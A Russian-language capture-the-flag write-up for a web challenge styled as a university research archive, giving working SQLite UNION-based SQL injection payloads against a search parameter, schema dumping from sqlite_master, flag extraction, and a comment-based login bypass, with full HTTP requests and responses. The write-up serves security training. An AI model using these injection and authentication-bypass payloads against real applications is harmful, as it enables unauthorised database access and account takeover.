# Writeup: Электронный архив научных трудов ГУАП

* **Категория:** Web
* **Уязвимости:** SQL Injection (SQLite UNION-based), Authentication Bypass (SQLi Login Bypass)
* **Целевой хост:** `https://thrillingly-unique-frogfish.cloudpub.ru`

---

## 1. Описание задачи и первичная разведка

Веб-приложение представляет собой каталог «Электронный архив научных трудов ГУАП — Отдел закрытых научно-исследовательских работ».

При исследовании функционала обнаружены два ключевых компонента:
1. **Каталог публикаций с поиском** на главной странице (`/?q=`).
2. **Форма авторизации для сотрудников** (`/login.php`), ведущая в защищённый раздел (`/admin.php`).

---

## 2. Анализ уязвимости SQL Injection (Вектор 1: Каталог)

### 2.1. Определение точки инъекции и СУБД

Поле поиска передаётся через GET-параметр `q`:
```http
GET /?q=test HTTP/1.1
Host: thrillingly-unique-frogfish.cloudpub.ru
```

При передаче специального символа `%'` приложение возвращает ошибку СУБД:
```html
<code>near "%": syntax error</code>
```
Характерный синтаксис ошибки указывает на использование **SQLite**.

### 2.2. Определение количества колонок

Методом перебора `ORDER BY` либо `UNION SELECT` определяем размерность исходного запроса.
Запрос с 6 колонками успешно отрабатывает без ошибок:

```sql
test' UNION SELECT 1,2,3,4,5,6--
```

В HTML-разметку возвращается карточка публикации, где отображаются переданные значения:
* Колонка 1: Инвентарный номер (`doc-id`)
* Колонка 2: Заголовок статьи (`card-title`)
* Колонка 3: Автор (`card-author`)
* Колонка 4: Год (`year-tag`)
* Колонка 5: Категория (`category-tag`)
* Колонка 6: Описание (`card-desc`)

### 2.3. Исследование схемы базы данных

Извлекаем структуру таблиц из системной таблицы SQLite `sqlite_master`:

```sql
test' UNION SELECT 1, type, name, tbl_name, rootpage, sql FROM sqlite_master--
```

**Результат (DDL таблиц):**
```sql
CREATE TABLE publications (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    title TEXT NOT NULL,
    author TEXT NOT NULL,
    year INTEGER NOT NULL,
    category TEXT NOT NULL,
    description TEXT NOT NULL
);

CREATE TABLE flag_vault (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    secret_code TEXT NOT NULL,
    description TEXT NOT NULL
);

CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT NOT NULL,
    password TEXT NOT NULL,
    role TEXT NOT NULL,
    full_name TEXT NOT NULL
);
```

### 2.4. Извлечение флага через UNION SELECT

В таблице `flag_vault` содержится столбец `secret_code`. Формируем пейлоад для вывода содержимого в заголовок карточки:

```sql
test' UNION SELECT id, secret_code, description, 4, 5, 6 FROM flag_vault--
```

**Полный URL запроса:**
```text
https://thrillingly-unique-frogfish.cloudpub.ru/?q=test%27+UNION+SELECT+id%2C+secret_code%2C+description%2C+4%2C+5%2C+6+FROM+flag_vault--
```

**Ответ:**
```html
<h3 class="card-title">cyberpoligonsuai{un10n_s3l3ct_7f3a9c}}</h3>
<p class="card-author">Автор: <strong>Секретный отчёт НИР ГУАП: Анализ протоколов защищённых аэрокосмических сетей передачи данных</strong></p>
```

---

## 3. Альтернативный вектор (Вектор 2: Обход авторизации /login.php)

Форма входа `/login.php` также уязвима к SQL-инъекции.

Отправляем POST-запрос с пейлоадом в поле `username`:
* **URL:** `https://thrillingly-unique-frogfish.cloudpub.ru/login.php`
* **POST-параметры:**
  * `username`: `admin_archive'--`
  * `password`: любой (например, `1`)

```http
POST /login.php HTTP/1.1
Host: thrillingly-unique-frogfish.cloudpub.ru
Content-Type: application/x-www-form-urlencoded

username=admin_archive%27--&password=1
```

Сервер успешно авторизует сессию под ролью администратора и выполняет редирект на `/admin.php`:

```html
<div class="classified-box">
    <div class="classified-badge">СОВЕРШЕННО СЕКРЕТНО / ЗАЩИЩЁННЫЙ КОНТУР ГУАП</div>
    <h2>Секретный отчёт № ГУАП-НИР-2026-СЕКРЕТ</h2>
    <p class="classified-desc">Секретный отчёт НИР ГУАП: Анализ протоколов защищённых аэрокосмических сетей передачи данных</p>

    <div class="flag-container">
        <span class="flag-label">Идентификатор закрытого сертификата (Флаг):</span>
        <div class="flag-box">
            <code id="flagText">cyberpoligonsuai{un10n_s3l3ct_7f3a9c}}</code>
            <button class="btn btn-copy">Копировать</button>
        </div>
    </div>
</div>
```

---

## 4. Флаг

1. 
   ```text
   cyberpoligonsuai{un10n_s3l3ct_7f3a9c}
   ```

